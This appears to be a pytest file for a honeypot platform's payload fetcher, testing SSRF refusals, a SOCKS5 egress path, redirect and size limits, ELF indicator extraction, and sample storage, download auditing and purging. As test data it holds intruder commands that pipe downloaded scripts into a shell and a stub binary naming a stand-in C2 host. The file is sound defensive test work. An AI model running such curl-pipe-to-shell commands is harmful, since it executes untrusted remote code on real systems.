"""Fetching what a research session asked for (fetcher.py): what is refused, the SOCKS5 path the worker takes
(a local SOCKS5 server stands in for Tor and resolves the test's names), what is kept of a payload, and the
finding, evidence, download and retention of one."""
import gzip
import http.server
import json
import socket
import socketserver
import struct
import threading
import uuid
from datetime import timedelta

import pytest
from django.db import transaction
from django.test import Client as HttpClient

from deceptionfield import capture, fetcher, services
from deceptionfield.contracts import Detail
from deceptionfield.models import AuditEvent, Fetch, Finding, Observation, Payload, Revision, Sensor

from factories import BASE

ELF = b"\x7fELF\x02\x01\x01" + b"\x00" * 9 + struct.pack("<HH", 2, 62) + b"\x00" * 40 + \
    b"connect http://45.95.147.12/c2 and 185.220.101.4 or 10.1.2.3 via evil-c2.xyz\x00" * 2
MANIFEST = {"listeners": [{"id": "telnet", "protocol": "telnet", "port": 2323}], "placements": []}
SEEN = {}


class Origin(http.server.BaseHTTPRequestHandler):
    """The intruder's server: /x.sh redirects to /bin, /bin serves the ELF, /big states 20 MB, /local redirects to
    a private address, /meta to the metadata address."""

    def do_GET(self):  # noqa: N802
        SEEN["agent"] = self.headers.get("User-Agent")
        routes = {"/x.sh": (302, {"Location": "/bin"}, b""), "/bin": (200, {}, ELF),
                  "/big": (200, {"Content-Length": str(20 * 1024 * 1024)}, b"x"),
                  "/local": (302, {"Location": "http://127.0.0.1:9/"}, b""),
                  "/meta": (302, {"Location": "http://169.254.169.254/latest/meta-data/"}, b""),
                  "/loop": (302, {"Location": "/loop"}, b"")}
        status, headers, body = routes.get(self.path, (404, {}, b""))
        self.send_response(status)
        for name, value in headers.items():
            self.send_header(name, value)
        if "Content-Length" not in headers:
            self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *args):
        pass


class Socks(socketserver.BaseRequestHandler):
    """SOCKS5 without authentication, CONNECT only; every name resolves to the origin server's address."""

    def handle(self):
        sock = self.request
        sock.recv(3)
        sock.sendall(b"\x05\x00")
        head = sock.recv(4)
        if head[3] == 3:
            name = sock.recv(sock.recv(1)[0]).decode()
            SEEN.setdefault("names", []).append(name)
        else:
            sock.recv(4 if head[3] == 1 else 16)
        port = struct.unpack(">H", sock.recv(2))[0]
        try:
            upstream = socket.create_connection(("127.0.0.1", self.server.origin if port in (80, 443) else port), 3)
        except OSError:
            sock.sendall(b"\x05\x05\x00\x01" + b"\x00" * 6)
            return
        sock.sendall(b"\x05\x00\x00\x01" + b"\x7f\x00\x00\x01" + struct.pack(">H", port))
        stop = threading.Event()

        def pipe(a, b):
            try:
                while not stop.is_set() and (data := a.recv(65536)):
                    b.sendall(data)
            except OSError:
                pass
            stop.set()
        threading.Thread(target=pipe, args=(upstream, sock), daemon=True).start()
        pipe(sock, upstream)
        upstream.close()


@pytest.fixture(scope="module")
def egress():
    origin = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Origin)
    proxy = socketserver.ThreadingTCPServer(("127.0.0.1", 0), Socks)
    proxy.daemon_threads = True
    proxy.origin = origin.server_address[1]
    for server in (origin, proxy):
        threading.Thread(target=server.serve_forever, daemon=True).start()
    yield f"socks5://127.0.0.1:{proxy.server_address[1]}"
    for server in (origin, proxy):
        server.shutdown()


@pytest.mark.parametrize("url", ["ftp://198.51.100.9/x", "file:///etc/passwd", "http://127.0.0.1/x",
                                 "http://10.0.0.5/x", "http://169.254.169.254/latest", "http://[::1]/x",
                                 "http://localhost/x", "http://nas.local/x", "http://intranet/x",
                                 "http://db.corp.internal/x", "http://0.0.0.0/x", "gopher://example.com/"])
def test_local_and_unusual_targets_are_refused(url):
    with pytest.raises(fetcher.Refused):
        fetcher.target(url)


def test_a_public_name_is_left_to_the_egress_to_resolve():
    assert fetcher.target("https://cdn.evil-c2.xyz:8443/a/b?x=1") == ("https", "cdn.evil-c2.xyz", 8443, "/a/b?x=1")


def test_the_user_agent_is_the_tool_the_intruder_named():
    commands = ["cd /tmp", "curl -s http://198.51.100.7/bot | sh", "wget http://203.0.113.9/x.sh"]
    assert fetcher.user_agent(commands, "http://198.51.100.7/bot").startswith("curl/")
    assert fetcher.user_agent(commands, "http://203.0.113.9/x.sh").startswith("Wget/")


def test_a_fetch_goes_through_the_proxy_which_resolves_the_name(egress):
    final, body = fetcher.get("http://payload.example/x.sh", "Wget/1.21.4", fetcher.connector(egress))
    assert (final, body) == ("http://payload.example/bin", ELF)
    assert SEEN["agent"] == "Wget/1.21.4" and "payload.example" in SEEN["names"]


@pytest.mark.parametrize("path, error", [("/local", fetcher.Refused), ("/meta", fetcher.Refused),
                                         ("/big", fetcher.Failed), ("/loop", fetcher.Failed),
                                         ("/missing", fetcher.Failed)])
def test_redirects_are_checked_and_size_and_count_are_bounded(egress, path, error):
    with pytest.raises(error):
        fetcher.get(f"http://payload.example{path}", "Wget/1.21.4", fetcher.connector(egress))


def test_direct_egress_needs_allow_direct_and_still_refuses_private_addresses(settings):
    settings.FETCH_ALLOW_DIRECT = False
    with pytest.raises(fetcher.Refused):
        fetcher.connector("direct")
    settings.FETCH_ALLOW_DIRECT = True
    with pytest.raises(fetcher.Refused):
        fetcher.connector("direct")("localhost", 80)


def test_what_is_kept_of_a_file_is_read_from_its_bytes_alone():
    facts = fetcher.analyse(ELF)
    assert (facts["kind"], facts["arch"], facts["size"]) == ("elf", "x86-64", len(ELF))
    assert facts["indicators"] == {"urls": ["http://45.95.147.12/c2"], "ips": ["45.95.147.12", "185.220.101.4"],
                                   "domains": ["evil-c2.xyz"]}
    pe = b"MZ" + b"\x00" * 58 + struct.pack("<I", 64) + b"PE\x00\x00" + struct.pack("<H", 0x14C) + b"\x00" * 20
    assert fetcher.kind(pe) == ("pe", "x86")
    assert fetcher.kind(b"#!/bin/sh\nwget x\n") == ("script", "")
    assert fetcher.kind(b"\x1f\x8b\x08" + b"\x00" * 20) == ("archive", "")
    assert fetcher.kind(b"<!DOCTYPE html><p>") == ("html", "")
    assert fetcher.kind(bytes(range(256)) * 4) == ("data", "")


def session_observation(urls, commands=(), site="a1", name="tn1"):
    sensor = Sensor.objects.filter(pk=name).first() or Sensor.objects.create(
        site_id=site, name=name, credential=name.ljust(64, "x"), capture="research")
    revision = Revision.objects.create(sensor=sensor, digest=uuid.uuid4().hex * 2, manifest=MANIFEST, actor="t")
    detail = Detail.model_validate({**capture.stream(b"", 10, 0.5), "credential": capture.credential(
        "telnet", "root", "admin", research=True), "session": capture.session(commands, urls, logged_in=True)})
    obs = Observation(event_id=uuid.uuid4(), sensor=sensor, revision=revision, observed=timezone_now(), audience="restricted",
                      listener="telnet", peer="203.0.113.7", action="connect", outcome="accepted",
                      detail=services.stored_detail(sensor, detail))
    with transaction.atomic():
        return services.admit(sensor, {obs.event_id: obs})[0]


@pytest.mark.django_db
def test_nothing_is_queued_unless_fetching_is_enabled(tenants, settings):
    settings.FETCH_ENABLED = False
    session_observation(["http://payload.example/x.sh"])
    assert not Fetch.objects.exists()


@pytest.mark.django_db
def test_a_session_url_is_fetched_kept_and_raises_a_finding_on_the_same_incident(tenants, settings, egress, tmp_path):
    settings.FETCH_ENABLED, settings.SAMPLES_DIR = True, tmp_path / "samples"
    source = session_observation(["http://payload.example/x.sh", "ftp://198.51.100.1/y"],
                                 ["curl http://payload.example/x.sh | sh"])
    session_observation(["http://payload.example/x.sh"])  # The same URL again: a repeat, not fetched twice.
    assert sorted(Fetch.objects.values_list("state", flat=True)) == ["queued", "queued", "repeat"]
    open_socket = fetcher.connector(egress)
    while (fetch := fetcher.claim(BASE)) is not None:
        fetcher.process(fetch, open_socket)
    assert sorted(Fetch.objects.values_list("url", "state", "reason")) == [
        ("ftp://198.51.100.1/y", "refused", "Only http and https are fetched"),
        ("http://payload.example/x.sh", "repeat", ""), ("http://payload.example/x.sh", "retrieved", "")]
    assert SEEN["agent"].startswith("curl/")
    payload = Payload.objects.get()
    assert (payload.kind, payload.arch, payload.size) == ("elf", "x86-64", len(ELF))
    kept = fetcher.sample_path(payload.sha256)
    assert gzip.decompress(kept.read_bytes()) == ELF and kept.stat().st_mode & 0o777 == 0o400
    finding = Finding.objects.get(rule="payload-retrieved")
    source_finding = Finding.objects.get(evidence=source)
    assert finding.incident_id == source_finding.incident_id and finding.severity == "high"

    http = HttpClient()
    http.force_login(tenants.users["boss"])
    body = http.get(f"/api/v1/findings/{finding.pk}/evidence").json()
    assert body["payload"]["sha256"] == payload.sha256 and body["payload"]["url"] == "http://payload.example/x.sh"
    assert body["payload"]["domains"] == ["evil-c2.xyz"] and body["attack"] == ["T1105"]

    viewer = HttpClient()
    viewer.force_login(tenants.users["admin_a"])
    assert viewer.get(f"/api/v1/payloads/{payload.sha256}").status_code == 404
    download = http.get(f"/api/v1/payloads/{payload.sha256}")
    assert download.status_code == 200 and download["Content-Type"] == "application/octet-stream"
    assert gzip.decompress(b"".join(download.streaming_content)) == ELF
    assert AuditEvent.objects.filter(action="payload.download", target_id=payload.sha256).count() == 1

    assert fetcher.purge(timezone_now() + timedelta(days=settings.RESEARCH_RETENTION_DAYS + 1)) == 1
    assert not kept.exists() and http.get(f"/api/v1/payloads/{payload.sha256}").status_code == 404
    assert json.dumps(http.get(f"/api/v1/findings/{finding.pk}/evidence").json()["payload"]["stored"]) == "false"


@pytest.mark.django_db
def test_a_claim_left_by_a_stopped_worker_is_failed_not_fetched_again(tenants, settings):
    settings.FETCH_ENABLED = True
    session_observation(["http://payload.example/bin"])
    fetch = fetcher.claim(BASE)
    assert fetcher.claim(BASE) is None
    assert fetcher.claim(BASE + timedelta(minutes=6)) is None
    fetch.refresh_from_db()
    assert (fetch.state, fetch.reason) == ("failed", "The fetch worker stopped")


def timezone_now():
    from django.utils import timezone
    return timezone.now()


@pytest.mark.django_db
def test_a_payload_finding_shares_the_files_hashes_and_url_as_stix(tenants, settings, egress, tmp_path):
    from deceptionfield import intelligence
    settings.FETCH_ENABLED, settings.SAMPLES_DIR = True, tmp_path / "samples"
    session_observation(["http://payload.example/bin"])
    fetcher.process(fetcher.claim(timezone_now()), fetcher.connector(egress))
    bundle = intelligence.bundle_for(Finding.objects.get(rule="payload-retrieved"))
    objects = {o["type"]: o for o in bundle["objects"]}
    assert objects["file"]["hashes"]["SHA-256"] == Payload.objects.get().sha256
    assert objects["url"]["value"] == "http://payload.example/bin"
    assert {objects["file"]["id"], objects["url"]["id"]} <= set(objects["observed-data"]["object_refs"])
